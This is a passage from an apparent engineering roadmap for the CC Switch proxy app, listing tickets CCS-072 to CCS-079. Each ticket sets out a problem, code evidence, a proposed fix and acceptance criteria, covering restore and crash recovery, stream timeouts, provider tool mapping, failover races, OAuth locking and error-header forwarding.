- `src-tauri/src/features/custom_tools.rs:970` @pr1 — list/save/delete/activate/import custom tools: sync file I/O
- `src-tauri/src/features/audit_log.rs:177` @pr1 — list_audit_events reads up to ~8 MB of jsonl synchronously
- `src-tauri/src/features/db_recovery.rs:198` @pr1 — restore_backup_for_recovery sync
- `src-tauri/src/commands/usage.rs:278` @main — sync_session_usage scans all session logs synchronously
- `src-tauri/src/commands/skill.rs:327` @main — install_skills_from_zip unzips synchronously
- `src-tauri/src/commands/provider.rs:103` @main — switch_provider is sync
- `src-tauri/src/commands/env.rs:8` @main — check_env_conflicts reads rc files/registry synchronously
- `src-tauri/src/services/sync_transport.rs:209` @pr1 — build_snapshot inline in async upload
- `src-tauri/src/services/sync_transport.rs:321` @pr1 — ensure_local_unchanged (full export) inline

**Proposal.** Convert these to `async fn` that call `run_blocking` / `timed_blocking_with_state`. This also adds them to CMD-30 timing. Extend tests/architecture.rs to fail when a `#[tauri::command]` in commands/ or features/ is a non-async fn, apart from an explicit allowlist of trivially cheap getters.

**Also covers**

- X4-21: Move heavy synchronous Tauri commands off the main thread
- B10-11: Run sync snapshot build, fingerprinting and import on the blocking pool instead of Tokio workers

**Acceptance criteria**

- [ ] All listed commands are async and use the blocking pool
- [ ] Architecture test fails when a new sync command doing I/O is added
- [ ] Frontend behaviour unchanged (commands keep their names and payloads)
- [ ] sync_session_usage, install_skills_from_zip, switch_provider and the env commands execute off the main thread
- [ ] Download with 100k proxy_request_logs rows completes restore_tables in under 2 s on a dev machine (bench)

Sources: P6-07 (finder-reported), X4-21 (finder-reported), B10-11 (verified:confirmed) · previous roadmap: DB-05, DB-35, DB-43, SEC-35

### CCS-072 — Commit stop/restore and crash recovery per app; keep takeover intent and notify on failure

`fix` · **P2** · M2 · track D (Proxy correctness) · severity medium · effort S · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B12 (88a55e216).

**Problem.** Suppose one CLI's restore fails: Gemini's .env is locked by an editor on Windows, ~/.codex/config.toml is read-only, or a backup JSON fails to parse (L1802). The user's 'turn proxy off' then leaves all four apps marked enabled with backups present. The UI shows a concatenated error, and the next launch takes over again every app the user just turned off.

**Verification notes.** Confirmed and still present on PR1. stop_with_restore (services/proxy/mod.rs:220-262@pr1) stops the server first. Then restore_live_configs().await? (L227) returns early on any aggregated error. restore_live_configs (restore.rs:29-52@pr1) restores every app and joins the errors. So when one app fails (e.g. an unreadable Codex config.toml), every app keeps enabled=1 and its backup, including apps whose live files were already restored. On success it clears enabled for a hard-coded list (L236), deletes all backups (L249) and clears all health, regardless of per-app outcome. The result: the UI shows takeover on while the server is stopped. ProviderService::switch then sees the stale backup (services/provider/mod.rs:2663-2671@pr1) and hot-switches the already-restored Claude, rewriting its live file to point at the stopped proxy (hot_switch.rs:7-22, :377-383@pr1). stop_with_restore_keep_state (mod.rs:267-297) and recover_from_crash (restore.rs:439-457@pr1) have the same all-or-nothing shape. Startup only logs the error (lib.rs:1879-1886@pr1).

**Evidence**

- `src-tauri/src/services/proxy/mod.rs:227` @pr1 — restore_live_configs()? returns early, leaving all flags and backups
- `src-tauri/src/services/proxy/mod.rs:236` @pr1 — hard-coded app list; global delete_all_live_backups at L249
- `src-tauri/src/services/proxy/mod.rs:267` @pr1 — stop_with_restore_keep_state has the same shape
- `src-tauri/src/services/proxy/restore.rs:439` @pr1 — recover_from_crash early return
- `src-tauri/src/lib.rs:2048` @pr1 — after one retry the takeover intent is cleared
- `src-tauri/src/lib.rs:2010` @pr1 — single fixed 2 s retry
- `src-tauri/src/services/proxy/mod.rs:141` @pr1 — bind failure wrapped as StartFailed, no PortUnavailable classification
- `src-tauri/src/commands/failover.rs:166` @pr1 — whole-row write after awaiting switch_proxy_target
- `src-tauri/src/database/dao/proxy.rs:370` @pr1 — update_proxy_config_for_app writes enabled and auto_failover_enabled
- `src-tauri/src/commands/failover.rs:204` @pr1 — disable branch read-modify-write

**Proposal.** Add teardown_app(app, keep_state). It holds switch_locks.lock_for_app(app) across: restore, delete_live_backup(app), (unless keep_state) enabled=0 via a single-column UPDATE, and clearing that app's health. stop_with_restore(_keep_state) loops over app_registry::takeover_app_types() (replacing the literal at mod.rs:236) and collects Vec<(AppType, Result)>. It returns a TakeoverError of a new kind (e.g. PartialRestore) listing the failing apps, so the UI can name them. recover_from_crash should delete only the backups it restored. Implement together with B1-10 (same restructure). Test in services/proxy/tests/lifecycle.rs: make the Codex restore fail via a read-only CODEX_HOME (PR1 test-home seam). Claude's backup must be deleted, its flag 0 and its live file original. Codex keeps its backup and flag 1, and the error names codex.

**Also covers**

- B1-08: Keep takeover intent and notify the UI when startup takeover restore fails
- B1-13: Stop update_proxy_config_for_app from overwriting takeover and failover runtime flags

**Acceptance criteria**

- [ ] Test: make the Codex restore fail (invalid backup JSON) and call stop_with_restore: Claude/Gemini/Grok backups are deleted and their enabled=0; Codex keeps its backup and enabled=1; the result names Codex
- [ ] Same partial-failure test for recover_from_crash
- [ ] The UI error identifies the failing app(s)
- [ ] Test: occupy the configured port and run restore_proxy_state_on_startup: the enabled flags remain 1 and the event is emitted
- [ ] Saving tunables never changes enabled or auto_failover_enabled (backend unit test with a conflicting payload)

Sources: B1-07 (verified:confirmed), B1-08 (verified:confirmed), B1-13 (verified:confirmed) · previous roadmap: CMD-18, CMD-46, DB-37, PROXY-48

### CCS-073 — Measure stream first-byte/idle timeouts on upstream bytes, not converter output

`fix` · **P2** · M2 · track D (Proxy correctness) · severity medium · effort S · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B13 (380fa2fd5).

**Problem.** Example: a Claude Code user uses an OpenAI-compatible provider such as OpenRouter, which sends ': OPENROUTER PROCESSING' comments while a slow or queued reasoning model has not produced tokens yet. If that silence lasts longer than streaming_idle_timeout (180 s for Claude), the response is cut off mid-stream with an idle-timeout error, even though bytes were arriving. The partial answer is lost and the turn has to be retried. Passthrough streams for the same provider do not have this problem.

**Verification notes.** Confirmed on PR #1. For converted streams, the timeout wrapper is applied after the converter. create_logged_passthrough_stream is called on the already converted stream at:
- handlers.rs:512@pr1 (the Claude transform passes sse_stream);
- handlers.rs:817@pr1 (Codex chat->responses);
- handlers.rs:1066@pr1 (Codex anthropic->responses).
Inside the wrapper, the first-byte and idle timers run on that stream's chunks (response_processor.rs:850-870@pr1). Converters emit nothing for upstream bytes they drop or buffer: keep-alive comments such as OpenRouter's ': PROCESSING', reasoning deltas with no Anthropic counterpart, and tool-argument accumulation. So a live upstream can trip the idle timeout.
PR #1 makes the consequence worse than on main. On expiry it calls report_stream_failure, which records a provider failure, and ends the stream with an error event (response_processor.rs:860-868@pr1). The wrapper's first-byte timer also restarts when the wrapper is created, even though the forwarder already primed the first upstream chunk.
Scope: phase timeouts apply only when auto-failover is on (TimeoutPolicy::from_app_config, pipeline/timeout.rs:65-74@pr1), and failover is off by default. Converter silence must also exceed the idle limit (180 s by default for Claude). So this affects failover users with reasoning models or gateways that send many keep-alives.
cray and upstream have the same structure.

**Evidence**

- `src-tauri/src/proxy/handlers.rs:512` @pr1 — The Claude transform wraps the converted sse_stream with the timeout wrapper
- `src-tauri/src/proxy/handlers.rs:817` @pr1 — Codex chat->responses: same pattern
- `src-tauri/src/proxy/handlers.rs:1066` @pr1 — Codex anthropic->responses: same pattern
- `src-tauri/src/proxy/response_processor.rs:850` @pr1 — Timers run on wrapped-stream chunks; on expiry report_stream_failure counts a provider failure

**Proposal.** 1. Enforce the timeouts on the raw upstream byte stream: wrap the upstream bytes_stream() in a small timeout adapter before the converter. It applies first-byte to the first chunk unless that chunk was already primed, and idle afterwards.
2. For converted callers, pass no timeouts to create_logged_passthrough_stream (for example timeouts: Option<StreamingTimeoutConfig> = None), so it only logs and collects usage.
3. Keep report_stream_failure in the upstream adapter, and emit the terminal error event in the client protocol after the converter.
4. Test: a mock OpenAI-chat upstream sends ': keep-alive' comments every second for longer than a 2 s idle limit, then completes. Assert the client stream completes and no breaker failure is recorded.

**Acceptance criteria**

- [ ] A mock upstream that sends ': ping' every 10 s for 300 s and then a final event completes through the Claude->OpenAI transform with a 180 s idle timeout
- [ ] A truly silent upstream still hits the idle timeout

Sources: B2-11 (verified:confirmed) · previous roadmap: PROXY-09

### CCS-074 — Map Anthropic server tools and Responses text.format correctly across bridges

`fix` · **P2** · M2 · track D (Proxy correctness) · severity medium · effort S · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream partial · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B15 (b554d3cc3, 469598fda, 7a6fbfd5f). Anthropic text.format part carried forward.

**Problem.** Claude Code's WebSearch tool sends a sub-request whose only tool is the web_search server tool. Through an openai_chat or openai_responses provider, the model sees a parameterless web_search function. If it calls it, Claude Code gets a client tool_use block instead of server_tool_use/web_search_tool_result blocks, so the search silently returns nothing. Validators that reject null descriptions fail the request outright.

**Verification notes.** Both tool mappers filter only BatchTool and turn every other tool into `{type: function, function: {name, description: t.get("description"), parameters: clean_schema(input_schema or {})}}`: transform.rs:246-260@pr1 (Chat, description at :256) and transform_responses.rs:246-261@pr1 (Responses, :255). Anthropic server tools (web_search_*, web_fetch_*, code_execution_*, text_editor_* and similar) have no input_schema or description, so they become parameterless function stubs. The model can call one, but the client expects the server to execute it and receives a plain tool_use. Claude Code's WebSearch, for example, gets no results. Separately, any tool without a description (common for MCP tools) is sent with `description: null`, which strict upstreams reject ("expected string, received null"), as upstream's bd247a4ad commit message records. Upstream bd247a4ad omits null descriptions. bdeaac759 adds hosted WebSearch emulation on the Responses path (~10k lines), but upstream's Chat path still emits stubs. docs/proxy/format-matrix.md@pr1 lists only `BatchTool dropped`. The ticket should be the S fix (drop server tools, omit null descriptions); the hosted web-search port is a separate L item.

**Evidence**

- `src-tauri/src/proxy/providers/transform.rs:256` @pr1 — description: t.get("description") sends null; server tools become stubs (mapper :246-260)
- `src-tauri/src/proxy/providers/transform_responses.rs:255` @pr1 — same mapper for Responses (:246-261)
- `src-tauri/src/proxy/providers/transform_codex_chat.rs:259` @pr1 — responses_to_chat_completions_with_reasoning: text.format never mapped to response_format
- `src-tauri/src/proxy/providers/transform_codex_chat.rs:22` @pr1 — passthrough list only covers a Chat-native response_format
- `src-tauri/src/proxy/providers/transform_codex_anthropic.rs:200` @pr1 — request builder ignores text.format
- `src-tauri/src/proxy/providers/transform_codex_chat.rs:594` @pr1 — unconditional backfill_tool_call_reasoning_placeholders call
- `src-tauri/src/proxy/providers/transform_codex_chat.rs:908` @pr1 — ensure_tool_call_reasoning_content inserts the placeholder
- `src-tauri/src/provider/mod.rs:374` @pr1 — CodexChatReasoningConfig.output_format (currently declarative only)
- `src-tauri/src/proxy/providers/transform.rs:525` @pr1 — reference: Claude to Chat placeholder gate

**Proposal.** In both mappers, skip tools whose `type` is present and not `custom` (Anthropic server tool types: web_search_*, web_fetch_*, code_execution_*, bash_*, text_editor_*, computer_*, memory_*), logging at debug. If tool_choice names a dropped tool, downgrade it to auto. Insert `description` only when it is a non-empty string. Add rows to docs/proxy/format-matrix.md. Tests: a web_search_20250305 tool produces no function entry; a tool without a description has no `description` key. Track the port of upstream bdeaac759 (map web_search to the Responses `web_search` tool, translate results to server_tool_use and web_search_tool_result) as a separate L ticket.

**Also covers**

- B3-13: Map Responses text.format structured outputs in the Codex Chat and Anthropic bridges
- B3-10: Gate the Codex to Chat 'tool call' reasoning_content placeholder on the provider's reasoning output format

**Acceptance criteria**

- [ ] A request whose only tool is web_search_20250305 produces no web_search function tool on the Chat path.
- [ ] On the Responses path it becomes a hosted web_search tool, or is dropped with a log if unsupported; both cases have unit tests.
- [ ] No converted tool has a null description.
- [ ] A request with text.format json_schema yields Chat response_format.json_schema with the same name, schema and strict.
- [ ] With reasoning_config None, no outgoing assistant message contains reasoning_content.

Sources: B3-12 (verified:confirmed), B3-13 (verified:confirmed), B3-10 (verified:confirmed) · previous roadmap: PROV-31

### CCS-075 — Count mid-stream failures as failures; ignore stale half-open probe outcomes

`fix` · **P2** · M2 · track D (Proxy correctness) · severity medium · effort M · applies to `pr1-new-code`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B13 (c72179661).

**Problem.** The dashboard, /metrics (ccswitch_proxy_requests_succeeded_total) and the flight recorder, which exists for debugging failed requests (PROXY-21), show 100% success while users get truncated answers. Least-latency ranks a provider that sends headers quickly and then stalls as the best one.

**Verification notes.** forward_with_retry writes the flight record as soon as forward_with_retry_inner returns, with success: result.is_ok() and the duration up to that point (forwarder.rs:451-462@pr1). commit_success counts RequestOutcome::Served (forwarder.rs:945-947). record_attempt_result(success) and record_latency are fed when the attempt is Served (forwarder.rs:613-628). For SSE responses, StreamHealthReporter::send (forwarder.rs:148-176) only sets last_error and reports to the breaker, via report_stream_failure called from response_processor.rs:865 and 951. Nothing revisits the request counters, the flight record or the latency EWMA. So ccswitch_proxy_requests_succeeded_total (metrics.rs:172), success_rate, per-provider attempt success and the flight record all say 'success' for a broken stream. The latency histogram's HELP already reads 'Time to upstream response headers' (metrics.rs:215), so it is honestly labelled and can stay. The real problems are the success accounting and the least-latency EWMA; least-latency is not selectable in the UI yet (P2-12).

**Evidence**

- `src-tauri/src/proxy/forwarder.rs:461` @pr1 — flight record success = result.is_ok() when headers arrive
- `src-tauri/src/proxy/forwarder.rs:945` @pr1 — Served counted when headers arrive
- `src-tauri/src/proxy/forwarder.rs:621` @pr1 — least-latency EWMA fed when headers arrive
- `src-tauri/src/proxy/forwarder.rs:148` @pr1 — StreamHealthReporter updates only last_error and the breaker
- `src-tauri/src/proxy/circuit_breaker.rs:470` @pr1 — record_success releases via release_half_open_permit with no generation check
- `src-tauri/src/proxy/circuit_breaker.rs:498` @pr1 — record_failure: same
- `src-tauri/src/proxy/circuit_breaker.rs:602` @pr1 — release_half_open_permit decrements the shared counter
- `src-tauri/src/proxy/circuit_breaker.rs:249` @pr1 — only the Drop path checks the generation
- `src-tauri/src/proxy/forwarder.rs:1040` @pr1 — transform_request_body(..).await? turns a request-side transform failure into an attempt failure
- `src-tauri/src/proxy/forwarder.rs:1417` @pr1 — TransformError is classified Retryable

**Proposal.** 1) Flight recorder: make record() return the record id; store it, plus app, provider and request start, in StreamHealthReporter. On report(false, msg), call a new flight_recorder::global().mark_stream_failed(id, error_excerpt(msg), total_ms), which sets success=false, appends a trace entry and updates duration. 2) Metrics: add ProxyMetrics::record_stream_failure(), which increments failed_requests and a new stream_failures counter (ccswitch_proxy_stream_failures_total) and decrements success_requests (saturating); success_rate follows. Alternatively, defer RequestOutcome::Served for SSE until stream end via the reporter. Also count the attempt as a failure in the per-provider counters. 3) Least latency: for SSE responses, call record_latency from report_stream_success rather than at forwarder.rs:621, or keep a separately keyed time-to-first-byte metric. 4) Test: a mock upstream that sends headers and partial SSE, then resets; assert the flight record has success=false with the error, requests_failed_total increments, success_rate < 100, and latency_ms() has no sample for the provider.

**Also covers**

- P3-13: Ignore stale HalfOpen probe outcomes when recording circuit-breaker results
- B2-07: Do not count request-side transform rejections against provider health

**Acceptance criteria**

- [ ] A mock upstream that sends headers and partial SSE, then resets, produces a flight record with success=false and the stream error
- [ ] requests_failed_total increments and success_rate drops below 100
- [ ] No least-latency sample is recorded for the broken stream
- [ ] A unit test reproduces the scenario and shows one probe admitted per generation
- [ ] A forward attempt that fails in the request transform leaves the breaker counters and provider_health unchanged (test)

Sources: P2-09 (verified:confirmed), P3-13 (finder-reported), B2-07 (verified:partially) · previous roadmap: PRODUCT-13, PROXY-09, PROXY-20, PROXY-21, PROXY-42

### CCS-076 — Fix failover and routing: stale switches, hysteresis, Gemini model rules, failover tail, round-robin, least-latency

`fix` · **P2** · M2 · track D (Proxy correctness) · severity medium · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B16 (7bddffb66).

**Problem.** (a) While a long request that already failed over to P2 is in flight, the user turns auto-failover off, or clicks a provider in the tray (which sets auto_failover_enabled=0). When the request succeeds, try_switch makes P2 current and overrides the explicit choice. (b) Overlapping requests that succeeded on different providers race, and the last spawned task wins regardless of order. (c) When the local current-provider setting is empty (fresh install, or cleared after an import), the first successful request is counted as a failover and rewrites the backup, the live file and the DB.

**Verification notes.** Confirmed and still present on PR1; PROXY-27 is only a partial mitigation. The forwarder spawns FailoverSwitchManager::try_switch whenever the provider that served a request differs from current_provider_id_at_start (proxy/forwarder.rs:948-957@pr1). try_switch (proxy/failover_switch.rs:41-77@pr1) only skips when the target is already current (is_current_provider, L63/L150) and dedupes in-flight switches. do_switch (L85-104) checks only proxy_config.enabled. It checks neither auto_failover_enabled nor whether the current provider is still the one the request started with. So a long streaming request that began before the user or the tray picked another provider can finish on a queue provider and switch away from the user's choice. The tray click (tray.rs:640-667@pr1) sets auto_failover=false and then switches, so a late try_switch overrides it. The hot switch has no compare-and-set. RequestContext takes the current provider from settings::get_current_provider (handler_context.rs:121@pr1), not the effective current. reset_circuit_breaker builds a throwaway FailoverSwitchManager (commands/proxy.rs:518-526@pr1), bypassing the shared dedupe state.

**Evidence**

- `src-tauri/src/proxy/forwarder.rs:956` @pr1 — try_switch spawned without expected-current provider
- `src-tauri/src/proxy/failover_switch.rs:85` @pr1 — do_switch checks only enabled
- `src-tauri/src/proxy/handler_context.rs:121` @pr1 — current provider read from local settings, not the effective current
- `src-tauri/src/commands/proxy.rs:521` @pr1 — throwaway FailoverSwitchManager in reset_circuit_breaker
- `src-tauri/src/proxy/provider_router.rs:61` @pr1 — queue ordered P1-first per request by default
- `src-tauri/src/proxy/routing.rs:150` @pr1 — default strategy Priority, sticky off (L164)
- `src-tauri/src/database/dao/providers.rs:513` @pr1 — each failover flip writes providers.is_current
- `src-tauri/src/proxy/handler_context.rs:124` @pr1 — request_model from body or 'unknown'
- `src-tauri/src/proxy/handler_context.rs:165` @pr1 — routing.route uses that value
- `src-tauri/src/proxy/handlers.rs:335` @pr1 — with_model_from_uri runs after routing

**Proposal.** Change the signature to try_switch(app_handle, app_type, expected_current: Option<&str>, target_id, target_name). In hot_switch_provider_inner, after acquiring the per-app lock, re-read get_effective_current_provider and the app's proxy_config. Return Ok(false) without emitting events if auto_failover_enabled is false, if the effective current differs from expected_current, or if the app is being torn down (B1-10/B1-17). Fill current_provider_id_at_start from the effective current provider (already in the PR1 request snapshot). Use state.failover_manager in reset_circuit_breaker. Tests: (a) P1 is current at request start, the user switches to P3, then try_switch(expected=P1, target=P2) leaves P3 current. (b) With auto_failover disabled, try_switch is a no-op.

**Also covers**

- B1-16: Make failover sticky with hysteresis instead of retrying P1 first on every request
- P2-10: Evaluate Gemini model routing rules on the URI model instead of 'unknown'
- P2-11: Keep failover tail for non-exclusive model rules and stop rules bypassing the breaker
- P2-13: Track round-robin and weighted state per candidate set, not per app
- P2-14: Stop least-latency from always trying unmeasured or failing providers first

**Acceptance criteria**

- [ ] Test: forwarder starts with current=A, current is switched to C, the request completes on B: current stays C
- [ ] Test: with auto_failover_enabled=0 when the request completes, no switch happens
- [ ] Test: local current unset and DB is_current=A, request served by A: failover_count stays 0 and no hot switch runs
- [ ] Simulation: P1 fails 30% of requests, below the breaker threshold; over 100 requests there are at most 2 switches
- [ ] Test: a Gemini request to /v1beta/models/gemini-2.5-flash:generateContent with rule 'gemini-2.5-flash*' tries the rule's provider first, and the trace names the rule
- [ ] Test: non-exclusive rule whose candidate A fails at runtime, then B is attempted
- [ ] Test: requests alternating between a 2-provider rule and a 3-provider default rotate evenly through both lists

Sources: B1-09 (verified:confirmed), B1-16 (verified:confirmed), P2-10 (verified:confirmed), P2-11 (verified:confirmed), P2-13 (verified:confirmed), P2-14 (verified:confirmed) · previous roadmap: PRODUCT-13, PROXY-11, PROXY-19, PROXY-27

### CCS-077 — OAuth control plane: read locks during polling, timeouts, single-flight refresh, 401 invalidation

`fix` · **P2** · M2 · track D (Proxy correctness) · severity medium · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream partial · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B16 (3abb90463, e0d010e76).

**Problem.** While the UI polls a device code (every 8 s or more, for the life of the code), each poll blocks all proxied Copilot traffic (or all Codex OAuth traffic) for that poll's round trip. If the connection stalls, one poll freezes that traffic for up to 600 s. setInterval keeps firing during slow polls, so writers queue up and run back to back; that can provoke GitHub `slow_down`, and the backend discards the new interval. Clicking remove or logout during an in-flight token refresh waits behind the refresh, and new proxy requests queue behind that writer.

**Verification notes.** auth_poll_for_account holds `.write()` on CopilotAuthState and CodexOAuthState across poll_for_token (commands/auth.rs:121,137@main; 123,139@pr1). That is 1-3 HTTPS calls on the shared client, whose total timeout is 600 s (http_client.rs:218@main, 306@pr1). Remove, set-default and logout also take write locks (auth.rs:248/255/276/283/303/307 and copilot.rs:44,73,107,121,151@pr1). No method on either manager takes &mut self (grep finds none), so exclusive access is unnecessary. Every managed-auth proxy request takes `.read()` on the same lock across token refresh and endpoint lookup (pipeline/auth.rs:78-79,103-104,134-135; forwarder.rs:1158-1161,1310@pr1). tokio's RwLock is fair, so a queued writer also blocks new readers. copilot_auth.rs:714@pr1 maps slow_down to AuthorizationPending and discards the new interval. useManagedAuth.ts:135@pr1 polls with setInterval(async) and no in-flight guard. The effect is real when an account is added, removed or logged out while the proxy carries traffic. Upstream v3.20.3 dropped the RwLock for Codex (CodexOAuthState(pub Arc<CodexOAuthManager>), commands/codex_oauth.rs:19@upstream), but Copilot and xAI still take write locks (auth.rs:168,205,352,401,435@upstream).

**Evidence**

- `src-tauri/src/commands/auth.rs:123` @pr1 — Copilot poll under write lock (also 139 Codex; 248/255/276/283/303/307 remove/default/logout)
- `src-tauri/src/commands/copilot.rs:44` @pr1 — legacy commands write-lock at 44,73,107,121,151
- `src-tauri/src/proxy/pipeline/auth.rs:79` @pr1 — per-request read lock held across the token refresh (also 104,135)
- `src-tauri/src/proxy/providers/copilot_auth.rs:714` @pr1 — slow_down mapped to AuthorizationPending
- `src-tauri/src/commands/copilot.rs:43` @main — write lock held across poll_for_token
- `src-tauri/src/commands/copilot.rs:72` @main — same in copilot_poll_for_account
- `src-tauri/src/commands/auth.rs:121` @main — managed-auth poll: Copilot write lock (Codex at 137)
- `src-tauri/src/proxy/providers/copilot_auth.rs:634` @main — poll_for_token takes &self and makes HTTP calls
- `src-tauri/src/commands/auth.rs:139` @pr1 — Codex OAuth: same
- `src-tauri/src/proxy/providers/copilot_auth.rs:1192` @pr1 — endpoint fetch, no timeout, under the endpoint mutex (1137)

**Proposal.** Change CopilotAuthState and CodexOAuthState to wrap Arc<Manager> directly, as upstream did for Codex (commands/codex_oauth.rs:19@upstream). Update construction in lib.rs:684-705@pr1 and the readers in pipeline/auth.rs and forwarder.rs. As a minimal fix, replace every `.0.write().await` in commands/auth.rs and commands/copilot.rs with `.read().await`. If logout or remove must exclude an in-flight refresh, take the per-account refresh mutex inside the manager without holding it across network I/O. In CopilotAuthManager::poll_for_token, return a new CopilotAuthError::SlowDown(interval) parsed from the GitHub response and surface the interval from auth_poll_for_account. In useManagedAuth.ts, replace setInterval with a self-rescheduling setTimeout that awaits each poll and adopts the returned interval. Test: a poll blocked on a non-responding local server does not delay get_valid_token_for_account on another task.

**Also covers**

- X2-05: Use read locks for Copilot/Codex OAuth polling instead of holding write locks over HTTP
- B8-23: Use read locks during OAuth device polling so proxy token reads are not blocked
- B4-06: Add per-request timeouts to the remaining Copilot/Codex OAuth control-plane calls (endpoint, models, device flow)
- P3-10: Share transient token-refresh failures across waiters; stop holding auth locks over I/O
- X2-06: Add a TTL and single-flight refresh to the Copilot models cache
- B4-08: Invalidate cached managed tokens on upstream 401 and use skew-proof expiry

**Acceptance criteria**

- [ ] No `.0.write()` remains on CopilotAuthState/CodexOAuthState in src-tauri/src/commands
- [ ] Test: a poll blocked on a slow mock server does not delay get_valid_token_for_account on another task
- [ ] The frontend never has more than one poll in flight, and slow_down lengthens the interval
- [ ] Test: while a mocked poll_for_token is pending, forwarder token retrieval acquires the lock within 10 ms
- [ ] No write guard is held across a network await in the auth and copilot commands (code review, plus a test with a slow mock poll showing a concurrent token read completes)
- [ ] Every .send() in copilot_auth.rs and codex_oauth_auth.rs has a per-request timeout of 30 s or less
- [ ] With a mock token endpoint that hangs, 5 concurrent requests make exactly one refresh attempt per backoff window

Sources: B4-03 (verified:confirmed), X2-05 (finder-reported), B8-23 (verified:confirmed), B4-06 (verified:confirmed), P3-10 (finder-reported), X2-06 (finder-reported), B4-08 (verified:confirmed) · previous roadmap: PERF-44

### CCS-078 — Forward upstream rate-limit headers and render errors in the client's protocol

`improve` · **P2** · M2 · track D (Proxy correctness) · severity medium · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B13 (cd909dd57).

**Problem.** On a 429 or 529, clients never see retry-after, x-should-retry, anthropic-ratelimit-* or request-id. The Anthropic and OpenAI SDKs then fall back to blind exponential backoff, which keeps hitting a rate-limited key, and users cannot quote a provider request id in support tickets. Claude Code cannot parse an OpenAI or Gemini error envelope, so it shows a generic error. On the raw path, a 3xx from a misconfigured base URL reaches the client without its Location header.

**Verification notes.** Partially confirmed.
The header loss is real on PR #1. ProxyError::UpstreamError { status, body } carries no headers (error.rs:39@pr1), and transport::upstream_error builds it from the status and body only (pipeline/transport.rs:263-289@pr1). So retry-after, x-should-retry, anthropic-ratelimit-* and request-id are dropped on every non-2xx response. Claude Code and the SDKs use retry-after and x-should-retry to schedule or stop retries, and subscription-limit messages depend on the ratelimit headers.
Body mapping: into_response passes upstream JSON through unchanged, whatever the client protocol (error.rs:110-139@pr1). Only Codex routes normalize errors (build_codex_proxy_error_response and codex_proxy_error_json, handlers.rs:1161 and 1187@pr1).
The handler-level non-2xx branches are dead (handlers.rs:795 and 943@pr1), because the retry loop already turns every non-2xx into an error (validate_response, forwarder.rs:1238-1244@pr1).
What is overstated:
- The Anthropic and OpenAI SDKs still surface the error.message of OpenAI- or Gemini-shaped envelopes, so clients do not break.
- The 'unbounded error body' concern is now capped at 1 MiB by MAX_ERROR_BODY_BYTES.
cray and upstream have the same header-less UpstreamError.

**Evidence**

- `src-tauri/src/proxy/error.rs:39` @pr1 — UpstreamError has no headers field
- `src-tauri/src/proxy/pipeline/transport.rs:263` @pr1 — upstream_error discards response headers
- `src-tauri/src/proxy/error.rs:110` @pr1 — Upstream JSON is passed through regardless of client protocol
- `src-tauri/src/proxy/handlers.rs:795` @pr1 — Dead non-2xx branch (also at 943)
- `src-tauri/src/proxy/pipeline/inbound.rs:76` @pr1 — Body read errors (including chunked Limited overflow) become Internal -> 500
- `src-tauri/src/proxy/error.rs:157` @pr1 — InvalidRequest is rendered with type proxy_error instead of invalid_request_error
- `src-tauri/src/proxy/server/access_guard.rs:361` @pr1 — body wrapped in Limited
- `src-tauri/src/proxy/pipeline/inbound.rs:78` @pr1 — limit error mapped to Internal (500)
- `src-tauri/src/proxy/server/access_guard.rs:674` @pr1 — test handler masks the bug by mapping any error to 413

**Proposal.** 1. Add headers: Option<http::HeaderMap> to ProxyError::UpstreamError, restricted to an allow-list: retry-after, retry-after-ms, x-should-retry, anthropic-ratelimit-*, x-ratelimit-*, request-id and x-request-id. Fill it in transport::upstream_error and copy the headers onto the response in IntoResponse.
2. Pass the client protocol (Anthropic, OpenAI, Responses or Gemini, already known from the route in FailedForward) to error rendering. For transformed routes, map foreign envelopes into the client's shape, generalizing codex_proxy_error_json.
3. Delete the dead non-2xx branches at handlers.rs:795 and 943.
4. Tests in proxy_e2e: (a) a mock upstream returning 429 with retry-after: 7 and x-should-retry: false delivers both headers to the client; (b) on the Claude->OpenAI transformed route, an OpenAI error body comes back as an Anthropic {type:error, error:{type, message}} envelope.

**Also covers**

- B2-20: Map inbound body read failures to 400/413 and use invalid_request_error for bad request bodies
- P2-20: Return 413 instead of 500 when a chunked request body exceeds the proxy limit

**Acceptance criteria**

- [ ] An upstream 429 with retry-after: 7 reaches the client with retry-after: 7
- [ ] A Claude client on an OpenAI-compatible provider gets an Anthropic-shaped error body for upstream 4xx and 5xx
- [ ] The unreachable !status.is_success() branches are removed
- [ ] Error bodies larger than the cap are truncated
- [ ] POST /v1/messages with body '{' returns 400 with an invalid_request_error body
- [ ] Test: a 65 MiB chunked body returns 413 request_too_large

Sources: B2-13 (verified:partially), B2-20 (verified:confirmed), P2-20 (verified:confirmed) · previous roadmap: PROXY-26, PROXY-31, SEC-14

### CCS-079 — Stop Gemini backfill resurrecting mcpServers and preserve settings.json comments

`fix` · **P2** · M2 · track E (Live config and local-data integrity) · severity medium · effort S · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B19 (e7067df93).

**Problem.** Scenario: switch Gemini A -> B, delete MCP server 'github' in CC Switch, change Gemini CLI preferences, then switch back to A.
- 'github' reappears in ~/.gemini/settings.json and is never removed.
- Any settings.json edits made while B was active are reverted to A's stale snapshot. Only selectedType is rewritten afterwards.

